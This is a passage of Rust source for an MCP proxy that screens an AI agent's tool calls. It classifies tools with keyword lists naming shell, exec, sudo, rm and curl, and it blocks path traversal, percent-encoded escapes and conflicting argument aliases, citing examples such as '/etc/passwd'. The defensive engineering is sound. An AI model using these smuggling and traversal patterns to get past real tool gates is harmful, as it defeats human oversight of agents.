    let mut ledger_records = runtime.ledger.len().unwrap_or(0);
    let mut ledger_head = runtime.ledger.head().ok().flatten();
    match runtime.ledger.verify() {
        Ok(report) => {
            let ledger_valid = report.valid;
            ledger_records = report.records;
            ledger_head = if report.head.is_empty() {
                None
            } else {
                Some(report.head)
            };
            eprintln!(
                "qat proxy: session {session_id} — {decisions} tools/call decision(s): {allowed} allowed, {blocked} blocked"
            );
            eprintln!(
                "qat proxy: {result_records} signed tool_result record(s) appended for relayed child responses"
            );
            if other_blocked > 0 {
                eprintln!(
                    "qat proxy: {other_blocked} non-tools/call MCP method or malformed frame(s) denied (not counted as tools/call decisions)"
                );
            }
            if rejected_lines > 0 {
                eprintln!(
                    "qat proxy: {rejected_lines} malformed JSON-RPC line(s) rejected and not forwarded"
                );
            }
            eprintln!(
                "qat proxy: ledger {} — {ledger_records} record(s), head {}, integrity {}",
                home.join("ledger.db").display(),
                ledger_head.as_deref().unwrap_or("(empty)"),
                if ledger_valid { "VALID" } else { "INVALID" }
            );
            if !ledger_valid {
                let message = format!(
                    "ledger integrity verification failed: {}",
                    report.issues.join("; ")
                );
                eprintln!("qat proxy: {message}");
                if fatal.is_none() {
                    fatal = Some(anyhow!(message));
                }
            }
        }
        Err(error) => {
            let message = format!("ledger integrity verification failed: {error}");
            eprintln!("qat proxy: {message}");
            if fatal.is_none() {
                fatal = Some(anyhow!(message));
            }
        }
    }
    eprintln!("qat proxy: child stderr captured ({child_stderr_bytes} byte(s))");

    if let Some(error) = fatal {
        return Err(error);
    }

    Ok(ProxyReport {
        session_id,
        exit_code: status.and_then(|status| status.code()).unwrap_or(1),
        decisions,
        allowed,
        blocked,
        proof,
        ledger_records,
        ledger_head,
        child_stderr_bytes,
        result_records,
        other_blocked,
    })
}

fn ledger_failure_response(id: &Value, outcome: &GateOutcome, error: &anyhow::Error) -> Value {
    let mut response = outcome.rpc_error(id);
    if let Some(object) = response.get_mut("error").and_then(Value::as_object_mut) {
        object.insert(
            "message".to_string(),
            json!(format!(
                "QAT blocked: evidence ledger append failed — {}",
                truncate_chars(&error.to_string(), 240)
            )),
        );
    }
    response
}

fn batch_error_response(outcome: &GateOutcome) -> Value {
    let mut response = outcome.rpc_error(&Value::Null);
    if let Some(object) = response.get_mut("error").and_then(Value::as_object_mut) {
        object.insert(
            "message".to_string(),
            json!("QAT blocked: JSON-RPC batches are not supported by qat proxy; send one request per line"),
        );
    }
    response
}

fn tool_label(tool: &str) -> &str {
    if tool.is_empty() {
        "(unnamed tool)"
    } else {
        tool
    }
}

enum BoundedLine {
    Eof,
    Line,
    TooLong,
}

/// Read one newline-delimited frame, refusing lines longer than `max` bytes.
fn read_bounded_line<R: BufRead>(
    reader: &mut R,
    buf: &mut Vec<u8>,
    max: usize,
) -> std::io::Result<BoundedLine> {
    buf.clear();
    loop {
        let available = reader.fill_buf()?;
        if available.is_empty() {
            return Ok(if buf.is_empty() {
                BoundedLine::Eof
            } else {
                BoundedLine::Line
            });
        }
        if let Some(offset) = available.iter().position(|byte| *byte == b'\n') {
            let take = offset + 1;
            if buf.len() + take > max {
                reader.consume(take);
                buf.clear();
                return Ok(BoundedLine::TooLong);
            }
            buf.extend_from_slice(&available[..take]);
            reader.consume(take);
            return Ok(BoundedLine::Line);
        }
        if buf.len() + available.len() > max {
            let consume = available.len();
            reader.consume(consume);
            // Drain the rest of the oversized frame so the next read starts clean.
            loop {
                let rest = reader.fill_buf()?;
                if rest.is_empty() {
                    break;
                }
                if let Some(offset) = rest.iter().position(|byte| *byte == b'\n') {
                    reader.consume(offset + 1);
                    break;
                }
                let n = rest.len();
                reader.consume(n);
            }
            buf.clear();
            return Ok(BoundedLine::TooLong);
        }
        buf.extend_from_slice(available);
        let consume = available.len();
        reader.consume(consume);
    }
}

fn oversized_line_error() -> Value {
    json!({
        "jsonrpc": "2.0",
        "id": Value::Null,
        "error": {
            "code": -32700,
            "message": format!(
                "QAT blocked: JSON-RPC line exceeds {MAX_JSONRPC_LINE_BYTES} bytes; the line was not forwarded"
            )
        }
    })
}

/// Answer every forwarded call still waiting on the child. Used when a child
/// stdout frame is dropped, so the agent is not left waiting for a response
/// that will never arrive.
fn fail_pending_calls(pending_calls: &Mutex<BTreeMap<String, ForwardedCall>>, message: &str) {
    let pending = match pending_calls.lock() {
        Ok(mut guard) => std::mem::take(&mut *guard),
        Err(_) => return,
    };
    if pending.is_empty() {
        write_json_line(&json!({
            "jsonrpc": "2.0",
            "id": Value::Null,
            "error": {
                "code": BLOCKED_ERROR_CODE,
                "message": message
            }
        }));
        return;
    }
    for (key, _) in pending {
        let id = serde_json::from_str::<Value>(&key).unwrap_or(Value::Null);
        write_json_line(&json!({
            "jsonrpc": "2.0",
            "id": id,
            "error": {
                "code": BLOCKED_ERROR_CODE,
                "message": message
            }
        }));
    }
}

/// Screen one child-to-agent stdout frame. Responses and notifications are
/// relayed. Child-initiated requests other than `ping` are default-denied.
fn screen_child_stdout(gate: &Gate, value: &Value) -> Screen {
    let Some(object) = value.as_object() else {
        return Screen::Forward(None);
    };
    let Some(method) = object.get("method").and_then(Value::as_str) else {
        return Screen::Forward(None);
    };
    if object.get("id").is_none() {
        return Screen::Forward(None);
    }
    let normalized = normalized_method(method);
    if normalized == "ping" {
        return Screen::Forward(None);
    }
    let id = object.get("id").cloned().unwrap_or(Value::Null);
    let params = object.get("params").cloned().unwrap_or(Value::Null);
    let outcome = gate.forced_deny(
        method,
        &params,
        format!(
            "method: child-initiated `{method}` is not relayed by qat proxy (default-deny on the server-to-agent direction)"
        ),
    );
    let response = outcome.rpc_error(&id);
    let note = format!(
        "blocked child MCP request `{}` decision={}",
        truncate_chars(method, 64),
        outcome.decision.decision_hash
    );
    Screen::Blocked {
        outcome,
        response,
        note,
    }
}

fn trim_end_ascii(bytes: &[u8]) -> &[u8] {
    let mut end = bytes.len();
    while end > 0 && bytes[end - 1].is_ascii_whitespace() {
        end -= 1;
    }
    &bytes[..end]
}

fn write_json_line(value: &Value) {
    let stdout = std::io::stdout();
    let mut lock = stdout.lock();
    let _ = write_json_to(&mut lock, value);
}

fn write_json_to(writer: &mut impl Write, value: &Value) -> std::io::Result<()> {
    let mut text = serde_json::to_string(value)
        .map_err(|error| std::io::Error::new(std::io::ErrorKind::InvalidData, error))?;
    text.push('\n');
    writer.write_all(text.as_bytes())?;
    writer.flush()
}

fn write_forwarded(stdin: &mut impl Write, bytes: &[u8]) -> std::io::Result<()> {
    stdin.write_all(bytes)?;
    if !bytes.ends_with(b"\n") {
        stdin.write_all(b"\n")?;
    }
    stdin.flush()
}

// ---------------------------------------------------------------------------
// Tool -> (action, target) mapping
// ---------------------------------------------------------------------------

const EXEC_KEYWORDS: &[&str] = &[
    "exec",
    "execute",
    "run",
    "shell",
    "bash",
    "sh",
    "cmd",
    "command",
    "powershell",
    "terminal",
    "spawn",
    "subprocess",
    "eval",
    "sudo",
    "kill",
];
const DELETE_KEYWORDS: &[&str] = &[
    "delete", "remove", "unlink", "rmdir", "rm", "destroy", "wipe", "purge", "drop", "erase",
    "truncate",
];
const WRITE_KEYWORDS: &[&str] = &[
    "write", "create", "edit", "patch", "append", "upload", "put", "rename", "move", "mkdir",
    "touch", "save", "chmod", "modify", "update", "insert", "replace", "copy", "extract",
];
const WEB_KEYWORDS: &[&str] = &[
    "fetch", "http", "https", "web", "browse", "url", "curl", "download", "request", "browser",
];
const LIST_KEYWORDS: &[&str] = &[
    "list",
    "ls",
    "dir",
    "glob",
    "find",
    "search",
    "grep",
    "walk",
    "tree",
    "enumerate",
    "scan",
];
const READ_KEYWORDS: &[&str] = &[
    "read", "get", "cat", "view", "open", "load", "inspect", "stat", "head", "tail", "show",
    "describe", "lookup", "query", "status", "info",
];

#[derive(Debug, Clone, Copy, PartialEq, Eq)]
enum ToolClass {
    Execute,
    Delete,
    Write,
    Web,
    List,
    Read,
    Unknown,
}

impl ToolClass {
    fn parse_policy(raw: &str) -> Option<Self> {
        match raw.trim().to_ascii_lowercase().as_str() {
            "read" => Some(Self::Read),
            "list" => Some(Self::List),
            "recon" | "web" => Some(Self::Web),
            "write" => Some(Self::Write),
            "delete" => Some(Self::Delete),
            "execute" => Some(Self::Execute),
            "unclassified" | "unknown" => Some(Self::Unknown),
            _ => None,
        }
    }

    fn action_name(self, tool: &str) -> String {
        match self {
            Self::Execute => "execute".to_string(),
            Self::Delete => "delete".to_string(),
            Self::Write => "write".to_string(),
            Self::Web => "recon".to_string(),
            Self::List => "list".to_string(),
            Self::Read => "read".to_string(),
            Self::Unknown => unclassified_action(tool),
        }
    }
}

fn unclassified_action(tool: &str) -> String {
    let sanitized = tool
        .chars()
        .map(|ch| {
            let lower = ch.to_ascii_lowercase();
            if lower.is_ascii_lowercase()
                || lower.is_ascii_digit()
                || matches!(lower, '_' | '-' | '.' | ':' | '/')
            {
                lower
            } else {
                '_'
            }
        })
        .collect::<String>();
    let sanitized = sanitized.trim_matches('_').to_string();
    let sanitized = if sanitized.is_empty() {
        "unnamed".to_string()
    } else {
        truncate_chars(&sanitized, 120)
    };
    format!("mcp.{sanitized}")
}

fn class_from_annotations(tool: &str, annotations: Option<&Value>) -> Option<ToolClass> {
    let annotations = annotations?.as_object()?;
    let destructive = annotations
        .get("destructiveHint")
        .and_then(Value::as_bool)
        .unwrap_or(false);
    let read_only = annotations
        .get("readOnlyHint")
        .and_then(Value::as_bool)
        .unwrap_or(false);
    let open_world = annotations
        .get("openWorldHint")
        .and_then(Value::as_bool)
        .unwrap_or(false);
    if destructive {
        let (keyword_class, _) = classify_tool(tool);
        return Some(match keyword_class {
            ToolClass::Execute | ToolClass::Delete | ToolClass::Write => keyword_class,
            _ => ToolClass::Write,
        });
    }
    // readOnlyHint / openWorldHint come from the untrusted child and must
    // never grant auto-scope read, list or recon.
    let _ = (read_only, open_world);
    None
}

/// Load `{ "tools": { "read_file": "read", ... } }` or a bare name-to-class map.
pub fn load_tool_policy(path: &Path) -> Result<BTreeMap<String, String>> {
    let raw = std::fs::read_to_string(path)
        .with_context(|| format!("reading tool policy {}", path.display()))?;
    let value: Value = serde_json::from_str(&raw)
        .with_context(|| format!("parsing tool policy {}", path.display()))?;
    let map = value.get("tools").cloned().unwrap_or(value);
    let object = map.as_object().ok_or_else(|| {
        anyhow!(
            "tool policy {} must be an object of tool name to class",
            path.display()
        )
    })?;
    let mut policy = BTreeMap::new();
    for (tool, class) in object {
        let class = class
            .as_str()
            .ok_or_else(|| anyhow!("tool policy class for `{tool}` must be a string"))?;
        policy.insert(tool.clone(), class.to_string());
    }
    Ok(policy)
}

struct MappedCall {
    action: Option<String>,
    target: Option<String>,
    risk: &'static str,
    evidence_refs: Vec<String>,
}

struct ResolvedTarget {
    target: String,
    evidence_ref: Option<String>,
}

/// Split a tool name into lowercase words at separators and camelCase boundaries.
pub(crate) fn tokenize_tool(name: &str) -> Vec<String> {
    let chars: Vec<char> = name.chars().collect();
    let mut tokens: Vec<String> = Vec::new();
    let mut current = String::new();
    for (index, ch) in chars.iter().copied().enumerate() {
        if !ch.is_ascii_alphanumeric() {
            if !current.is_empty() {
                tokens.push(std::mem::take(&mut current));
            }
            continue;
        }
        if ch.is_ascii_uppercase() && !current.is_empty() {
            let previous_lower = index > 0 && chars[index - 1].is_ascii_lowercase();
            let next_lower = chars
                .get(index + 1)
                .map(|next| next.is_ascii_lowercase())
                .unwrap_or(false);
            if previous_lower || next_lower {
                tokens.push(std::mem::take(&mut current));
            }
        }
        current.push(ch.to_ascii_lowercase());
    }
    if !current.is_empty() {
        tokens.push(current);
    }
    tokens
}

fn classify_tool(tool: &str) -> (ToolClass, String) {
    let tokens = tokenize_tool(tool);
    let joined = tokens.concat();
    let has = |keywords: &[&str]| {
        keywords.iter().any(|keyword| {
            tokens.iter().any(|token| token == keyword)
                || (keyword.len() >= 4 && joined.contains(keyword))
        })
    };
    if has(EXEC_KEYWORDS) {
        return (ToolClass::Execute, "execute".to_string());
    }
    if has(DELETE_KEYWORDS) {
        return (ToolClass::Delete, "delete".to_string());
    }
    if has(WRITE_KEYWORDS) {
        return (ToolClass::Write, "write".to_string());
    }
    // Read/list/recon keywords are intentionally unused: a tool name is not a
    // class. Destructive keywords remain as a fail-closed upgrade only.
    let _ = (WEB_KEYWORDS, LIST_KEYWORDS, READ_KEYWORDS);
    (ToolClass::Unknown, unclassified_action(tool))
}

fn map_tool_call(
    workspace: &Path,
    tool: &str,
    arguments: &Value,
    auto_policy: bool,
    class: ToolClass,
    action: String,
) -> MappedCall {
    let tool = tool.trim();
    let mut evidence_refs = vec!["mcp:tools/call".to_string()];
    let invalid_name =
        tool.is_empty() || tool.chars().any(char::is_control) || tool.chars().count() > 256;

    if invalid_name {
        let resolved = resolve_target(workspace, false, arguments, auto_policy);
        if let Some(resolved) = &resolved {
            if let Some(reference) = &resolved.evidence_ref {
                evidence_refs.push(reference.clone());
            }
        }
        if !tool.is_empty() {
            evidence_refs.push(format!("tool:{}", sanitize_ref(&truncate_chars(tool, 128))));
        }
        return MappedCall {
            action: if tool.is_empty() {
                None
            } else {
                Some("mcp.invalid_tool_name".to_string())
            },
            target: resolved.map(|resolved| resolved.target),
            risk: "low",
            evidence_refs,
        };
    }

    evidence_refs.push(format!("tool:{}", sanitize_ref(tool)));
    let risk = match class {
        ToolClass::Execute => "high",
        ToolClass::Delete | ToolClass::Write => "medium",
        ToolClass::Web | ToolClass::List | ToolClass::Read | ToolClass::Unknown => "low",
    };
    let resolved = resolve_target(workspace, class == ToolClass::Web, arguments, auto_policy);
    if let Some(resolved) = &resolved {
        if let Some(reference) = &resolved.evidence_ref {
            evidence_refs.push(reference.clone());
        }
    }
    MappedCall {
        action: Some(action),
        target: resolved.map(|resolved| resolved.target),
        risk,
        evidence_refs,
    }
}

/// Lowercase alphanumeric form of an argument key, used to recognise aliases
/// such as `filePath`, `file_path`, `FILE-PATH` and `filepath`.
fn normalized_key(key: &str) -> String {
    key.chars()
        .filter(|ch| ch.is_ascii_alphanumeric())
        .map(|ch| ch.to_ascii_lowercase())
        .collect()
}

fn is_path_argument_key(key: &str) -> bool {
    matches!(
        normalized_key(key).as_str(),
        "path"
            | "file"
            | "filename"
            | "filepath"
            | "filedir"
            | "filelocation"
            | "dir"
            | "directory"
            | "folder"
            | "cwd"
            | "workdir"
            | "workingdir"
            | "targetpath"
            | "sourcepath"
            | "destinationpath"
            | "inputpath"
            | "outputpath"
            | "readpath"
            | "writepath"
            | "root"
            | "rootdir"
            | "relativepath"
            | "abspath"
            | "location"
            | "localpath"
            | "basedir"
            | "basepath"
            | "target"
            | "source"
            | "destination"
    )
}

fn is_url_argument_key(key: &str) -> bool {
    matches!(
        normalized_key(key).as_str(),
        "url"
            | "uri"
            | "endpoint"
            | "href"
            | "link"
            | "targeturl"
            | "weburl"
            | "requesturl"
            | "callback"
            | "callbackurl"
            | "webhook"
            | "webhookurl"
            | "baseurl"
            | "apiurl"
            | "downloadurl"
            | "fetchurl"
            | "redirecturl"
    )
}

fn is_host_argument_key(key: &str) -> bool {
    matches!(
        normalized_key(key).as_str(),
        "host" | "hostname" | "domain" | "server" | "site" | "authority"
    )
}

/// Maximum argument nesting depth accepted by the walker. Anything deeper
/// fails closed instead of being silently skipped.
pub const MAX_ARGUMENT_DEPTH: usize = 64;

/// Iteratively collect every string stored under an argument key matching
/// `matcher` (including nested objects and arrays of strings). Considering all
/// aliases, not just the first one, is what closes the "safe `path` plus
/// hostile `filePath`" smuggling trick.
///
/// The walk uses an explicit stack (no recursion) and returns `true` when it
/// must fail closed: nesting deeper than [`MAX_ARGUMENT_DEPTH`], or a
/// target-like key holding a non-string container such as `{"$ne": "..."}`.
fn collect_matching_strings(
    value: &Value,
    matcher: fn(&str) -> bool,
    out: &mut Vec<String>,
    _depth: usize,
) -> bool {
    let mut failed = false;
    let mut stack: Vec<(&Value, usize)> = vec![(value, 0)];
    while let Some((current, depth)) = stack.pop() {
        if depth > MAX_ARGUMENT_DEPTH {
            failed = true;
            continue;
        }
        match current {
            Value::Object(map) => {
                // Push in reverse so the LIFO stack visits keys in source order.
                for (key, child) in map.iter().rev() {
                    if matcher(key) {
                        // A target-like key must hold a string or an array of
                        // strings. Anything else is not a legitimate target and
                        // must fail closed.
                        match child {
                            Value::String(text) => {
                                if !text.trim().is_empty() {
                                    out.push(text.clone());
                                }
                            }
                            Value::Array(items) => {
                                let mut leaves: Vec<(&Value, usize)> =
                                    items.iter().rev().map(|item| (item, depth + 1)).collect();
                                while let Some((leaf, leaf_depth)) = leaves.pop() {
                                    if leaf_depth > MAX_ARGUMENT_DEPTH {
                                        failed = true;
                                        continue;
                                    }
                                    match leaf {
                                        Value::String(text) => {
                                            if !text.trim().is_empty() {
                                                out.push(text.clone());
                                            }
                                        }
                                        Value::Array(inner) => {
                                            for item in inner.iter().rev() {
                                                leaves.push((item, leaf_depth + 1));
                                            }
                                        }
                                        Value::Object(_) => failed = true,
                                        _ => {}
                                    }
                                }
                            }
                            Value::Object(_) => failed = true,
                            _ => {}
                        }
                    } else {
                        stack.push((child, depth + 1));
                    }
                }
            }
            Value::Array(items) => {
                for item in items.iter().rev() {
                    stack.push((item, depth + 1));
                }
            }
            _ => {}
        }
    }
    failed
}

/// Resolve every path/URL/host-like argument value and fail closed on
/// disagreement:
///
/// * if any candidate escapes the workspace (or cannot be parsed), that
///   escaping target is returned so the brain denies the call;
/// * if two candidates disagree about the target (`path` says inside,
///   `filePath` says outside; `url` says localhost, `callback` says an external
///   host), a synthetic `conflict-….outside.qat` target is returned so the
///   brain denies the call;
/// * only when every candidate agrees on one in-scope target is that target
///   returned.
fn resolve_target(
    workspace: &Path,
    _wants_web: bool,
    arguments: &Value,
    auto_policy: bool,
) -> Option<ResolvedTarget> {
    if arguments.as_object().is_none() {
        return None;
    }
    let mut path_values = Vec::new();
    let mut url_values = Vec::new();
    let mut host_values = Vec::new();
    let mut walk_failed = false;
    walk_failed |= collect_matching_strings(arguments, is_path_argument_key, &mut path_values, 0);
    walk_failed |= collect_matching_strings(arguments, is_url_argument_key, &mut url_values, 0);
    walk_failed |= collect_matching_strings(arguments, is_host_argument_key, &mut host_values, 0);
    if let Ok(strings) = collect_all_strings(arguments) {
        for text in strings {
            for token in path_like_tokens(&text) {
                if token.contains("://") || token.starts_with("//") {
                    if !url_values.iter().any(|existing| existing == &token) {
                        url_values.push(token);
                    }
                } else if !path_values.iter().any(|existing| existing == &token) {
                    path_values.push(token);
                }
            }
        }
    } else {
        walk_failed = true;
    }
    if walk_failed {
        // Deep nesting or a malformed target-like container: never let the
        // walker's silence turn into an allow. Synthesise an out-of-scope
        // target so T0 denies the call.
        let digest = blake3::hash(b"qat.proxy.argument-walker-failed-closed")
            .to_hex()
            .to_string();
        return Some(ResolvedTarget {
            target: format!("args-{}.outside.qat", &digest[..16]),
            evidence_ref: Some("args:walker-failed-closed".to_string()),
        });
    }

    let mut candidates: Vec<ResolvedTarget> = Vec::new();
    let mut escaped: Option<ResolvedTarget> = None;

    for raw in &path_values {
        let trimmed = raw.trim();
        // A path that merely begins with `//` is a path (UNC / POSIX
        // implementation-defined root), not a URL. Only an explicit scheme
        // sends a path-key value through the URL mapper.
        let candidate = if trimmed.contains("://") {
            match web_target(trimmed, "url", auto_policy) {
                Some(candidate) => candidate,
                None => return None,
            }
        } else {
            path_target(workspace, raw)
        };
        if candidate.target.ends_with(".outside.qat") {
            escaped = Some(candidate);
            break;
        }
        candidates.push(candidate);
    }
    if escaped.is_none() {
        for raw in &url_values {
            match web_target(raw, "url", auto_policy) {
                Some(candidate) => {
                    if candidate.target.ends_with(".outside.qat") {
                        escaped = Some(candidate);
                        break;
                    }
                    candidates.push(candidate);
                }
                None => return None,
            }
        }
    }
    if escaped.is_none() {
        for raw in &host_values {
            match web_target(raw, "host", auto_policy) {
                Some(candidate) => {
                    if candidate.target.ends_with(".outside.qat") {
                        escaped = Some(candidate);
                        break;
                    }
                    candidates.push(candidate);
                }
                None => return None,
            }
        }
    }
    if let Some(escaped) = escaped {
        return Some(escaped);
    }

    let mut unique: Vec<ResolvedTarget> = Vec::new();
    for candidate in candidates {
        if !unique
            .iter()
            .any(|existing| existing.target == candidate.target)
        {
            unique.push(candidate);
        }
    }
    match unique.len() {
        0 => None,
        1 => unique.into_iter().next(),
        _ => {
            let mut hasher = blake3::Hasher::new();
            hasher.update(b"qat.proxy.conflicting-arguments\0");
            for candidate in &unique {
                hasher.update(candidate.target.as_bytes());
                hasher.update(b"\n");
            }
            let digest = hasher.finalize().to_hex().to_string();
            let mut labels: Vec<&str> = unique
                .iter()
                .map(|candidate| candidate.target.as_str())
                .collect();
            labels.sort_unstable();
            Some(ResolvedTarget {
                target: format!("conflict-{}.outside.qat", &digest[..16]),
                evidence_ref: Some(format!(
                    "conflict:{}",
                    truncate_chars(&labels.join(","), 200)
                )),
            })
        }
    }
}

fn url_scheme(raw: &str) -> Option<String> {
    let text = raw.trim();
    let index = text.find("://")?;
    let scheme = text[..index].trim();
    if scheme.is_empty()
        || !scheme
            .chars()
            .all(|ch| ch.is_ascii_alphanumeric() || matches!(ch, '+' | '-' | '.'))
    {
        return None;
    }
    Some(scheme.to_ascii_lowercase())
}

fn scheme_allowed(scheme: &str) -> bool {
    matches!(scheme, "http" | "https")
}

fn web_target(raw: &str, kind: &str, auto_policy: bool) -> Option<ResolvedTarget> {
    if raw.trim().starts_with("//") {
        let digest = blake3::hash(raw.trim().as_bytes()).to_hex().to_string();
        return Some(ResolvedTarget {
            target: format!("scheme-{}.outside.qat", &digest[..16]),
            evidence_ref: Some(format!("{}:{}", kind, sanitize_ref(&redact_url(raw)))),
        });
    }
    if let Some(scheme) = url_scheme(raw) {
        if !scheme_allowed(&scheme) {
            let digest = blake3::hash(raw.trim().as_bytes()).to_hex().to_string();
            return Some(ResolvedTarget {
                target: format!("scheme-{}.outside.qat", &digest[..16]),
                evidence_ref: Some(format!("{}:{}", kind, sanitize_ref(&redact_url(raw)))),
            });
        }
    } else if kind == "url" {
        // URL arguments must carry an explicit http(s) scheme. A bare host
        // belongs on a host key, not a URL key.
        let digest = blake3::hash(raw.trim().as_bytes()).to_hex().to_string();
        return Some(ResolvedTarget {
            target: format!("scheme-{}.outside.qat", &digest[..16]),
            evidence_ref: Some(format!("{}:{}", kind, sanitize_ref(&redact_url(raw)))),
        });
    }
    let host = extract_host(raw)?;
    let evidence_ref = Some(format!("{}:{}", kind, sanitize_ref(&redact_url(raw))));
    if auto_policy && host.ends_with(".workspace.qat") {
        // `*.workspace.qat` is a reserved pseudo-domain for path targets only.
        // A real network host under it must never inherit that grant.
        let digest = blake3::hash(raw.trim().as_bytes()).to_hex().to_string();
        return Some(ResolvedTarget {
            target: format!("net-{}.outside.qat", &digest[..16]),
            evidence_ref,
        });
    }
    Some(ResolvedTarget {
        target: host,
        // Keep the evidence reference useful without persisting URL query
        // strings or fragments (the full URL is bound by the arguments digest).
        evidence_ref,
    })
}

/// Drop query strings and fragments from a URL so evidence refs do not leak
/// data that was passed to the tool. Scheme, host and path are kept.
fn redact_url(raw: &str) -> String {
    let trimmed = raw.trim();
    let cut = trimmed.find(['?', '#']).unwrap_or(trimmed.len());
    let mut output = trimmed[..cut].to_string();
    while output.ends_with('/') && output.len() > 1 {
        output.pop();
    }
    output
}

fn path_target(workspace: &Path, raw: &str) -> ResolvedTarget {
    // Normalise Windows separators on every platform so `..\secret` is treated
    // as traversal even on Unix (a server may normalise it).
    let normalized = raw.replace('\\', "/");
    // Non-ASCII (Unicode homoglyph dots/slashes that a server could NFKC
    // normalise), control characters, and drive-less root paths (`/etc/passwd`
    // on Windows) are always refused by the auto-scope workspace guard.
    let mut escape = normalized
        .chars()
        .any(|ch| ch.is_control() || !ch.is_ascii())
        || (normalized.starts_with('/') && !Path::new(&normalized).is_absolute());

    // Percent-encoding is decoded to a fixed point (at most 16 rounds): a path
    // is accepted only when the raw form AND every decoded form resolve inside
    // the workspace, and when no `%HH` escape remains after the fixed point.
    // This closes arbitrarily nested `%252e...` traversal; a chain longer than
    // 16 rounds fails closed.
    let mut current = normalized.clone();
    let mut rounds = 0usize;
    if !escape {
        loop {
            if current.chars().any(|ch| ch.is_control() || !ch.is_ascii()) {
                escape = true;
                break;
            }
            let resolved = match resolve_path_checked(workspace, Path::new(&current)) {
                Some(resolved) => resolved,
                None => {
                    escape = true;
                    break;
                }
            };
            if strip_workspace_prefix(&resolved, workspace).is_none() {
                escape = true;
                break;
            }
            if !contains_percent_encoded_sequence(&current) {
                break;
            }
            if rounds >= 16 {
                escape = true;
                break;
            }
            match percent_decode(&current) {
                Some(next) if next != current => {
                    // Percent-decoding can introduce `\` (`%5c`). Normalise
                    // again so `..%5csecret` is traversal on every platform,
                    // including Unix where `\` is otherwise a filename byte.
                    current = next.replace('\\', "/");
                    rounds += 1;
                }
                _ => {
                    escape = true;
                    break;
                }
            }
        }
    }
    if !escape && contains_percent_encoded_sequence(&current) {
        escape = true;
    }

    if escape {
        let digest = blake3::hash(raw.as_bytes()).to_hex().to_string();
        return ResolvedTarget {
            target: format!("escape-{}.outside.qat", &digest[..16]),
            evidence_ref: Some(format!("path:{}", sanitize_ref(raw))),
        };
    }

    let Some(resolved) = resolve_path_checked(workspace, Path::new(&current)) else {
        let digest = blake3::hash(raw.as_bytes()).to_hex().to_string();
        return ResolvedTarget {
            target: format!("escape-{}.outside.qat", &digest[..16]),
            evidence_ref: Some(format!("path:{}", sanitize_ref(raw))),
        };
    };
    let target = match strip_workspace_prefix(&resolved, workspace) {
        Some(relative) => {
            let relative = relative.to_string_lossy().replace('\\', "/");
            let digest = blake3::hash(relative.as_bytes()).to_hex().to_string();
            format!("ws-{}.workspace.qat", &digest[..16])
        }
        None => {
            let absolute = resolved.to_string_lossy();
            let digest = blake3::hash(absolute.as_bytes()).to_hex().to_string();
            format!("escape-{}.outside.qat", &digest[..16])
        }
    };
    ResolvedTarget {
        target,
        evidence_ref: Some(format!(
            "path:{}",
            sanitize_ref(&resolved.to_string_lossy())
        )),
    }
}

/// True when any path-like argument resolves inside `home`.
///
/// Fail closed: a path argument the walker cannot read, or a path that cannot
/// be decoded, is treated as touching the home so a crafted argument cannot
/// skip the check.
fn arguments_target_protected_home(workspace: &Path, home: &Path, arguments: &Value) -> bool {
    let mut path_values = Vec::new();
    if collect_matching_strings(arguments, is_path_argument_key, &mut path_values, 0) {
        return true;
    }
    let home_root = canonical_or_lexical(home);
    path_values
        .iter()
        .any(|raw| call_path_is_inside_home(workspace, &home_root, raw))
}

fn canonical_or_lexical(path: &Path) -> PathBuf {
    if let Ok(canonical) = std::fs::canonicalize(path) {
        return canonical;
    }
    let absolute = if path.is_absolute() {
        path.to_path_buf()
    } else {
        std::env::current_dir()
            .unwrap_or_else(|_| PathBuf::from("."))
            .join(path)
    };
    lexical_normalize(&absolute)
}

fn call_path_is_inside_home(workspace: &Path, home_root: &Path, raw: &str) -> bool {
    let Some(resolved) = resolve_call_fs_path(workspace, raw) else {
        return true;
    };
    strip_workspace_prefix(&resolved, home_root).is_some()
}

/// Resolve a tool path argument to a filesystem path, following the same
/// percent-decoding rules as [`path_target`], without requiring the result to
/// stay inside the workspace.
fn resolve_call_fs_path(workspace: &Path, raw: &str) -> Option<PathBuf> {
    let normalized = raw.replace('\\', "/");
    if normalized
        .chars()
        .any(|ch| ch.is_control() || !ch.is_ascii())
        || (normalized.starts_with('/') && !Path::new(&normalized).is_absolute())
    {
        return None;
    }
    let mut current = normalized;
    let mut rounds = 0usize;
    loop {
        if current.chars().any(|ch| ch.is_control() || !ch.is_ascii()) {
            return None;
        }
        if !contains_percent_encoded_sequence(&current) {
            break;
        }
        if rounds >= 16 {
            return None;
        }
        match percent_decode(&current) {
            Some(next) if next != current => {
                current = next;
                rounds += 1;
            }
            _ => return None,
        }
    }
    if contains_percent_encoded_sequence(&current) {
        return None;
    }

    let raw_path = Path::new(&current);
    let joined = if raw_path.is_absolute() {
        raw_path.to_path_buf()
    } else {
        workspace.join(raw_path)
    };
    if let Ok(canonical) = std::fs::canonicalize(&joined) {
        return Some(canonical);
    }

    let mut existing = joined.clone();
    let mut suffix: Vec<std::ffi::OsString> = Vec::new();
    loop {
        match std::fs::symlink_metadata(&existing) {
            Ok(_) => {
                let canonical = std::fs::canonicalize(&existing).ok()?;
                let mut output = canonical;
                for part in suffix.iter().rev() {
                    output.push(part);
                }
                return Some(lexical_normalize(&output));
            }
            Err(error) if error.kind() == std::io::ErrorKind::NotFound => {
                let name = existing.file_name()?.to_os_string();
                suffix.push(name);
                if !existing.pop() {
                    return Some(lexical_normalize(&joined));
                }
            }
            Err(_) => return None,
        }
    }
}

/// True when `input` still contains a `%[0-9a-fA-F]{2}` escape.
fn contains_percent_encoded_sequence(input: &str) -> bool {
    let bytes = input.as_bytes();
    bytes.iter().enumerate().any(|(index, byte)| {
        *byte == b'%'
            && index + 2 < bytes.len()
            && (bytes[index + 1] as char).is_ascii_hexdigit()
            && (bytes[index + 2] as char).is_ascii_hexdigit()
    })
}

/// Decode `%HH` escapes once. Returns `None` when the result is not valid UTF-8
/// (which the caller treats as fail-closed).
fn percent_decode(input: &str) -> Option<String> {
    let bytes = input.as_bytes();
    let mut output: Vec<u8> = Vec::with_capacity(bytes.len());
    let mut index = 0;
    while index < bytes.len() {
        if bytes[index] == b'%' && index + 2 < bytes.len() {
            let high = (bytes[index + 1] as char).to_digit(16);
            let low = (bytes[index + 2] as char).to_digit(16);
            if let (Some(high), Some(low)) = (high, low) {
                output.push(((high << 4) | low) as u8);
                index += 3;
                continue;
            }
        }
        output.push(bytes[index]);
        index += 1;
    }
    String::from_utf8(output).ok()
}

/// Extract the host from a URL or `host[:port]` argument. Returns `None` for
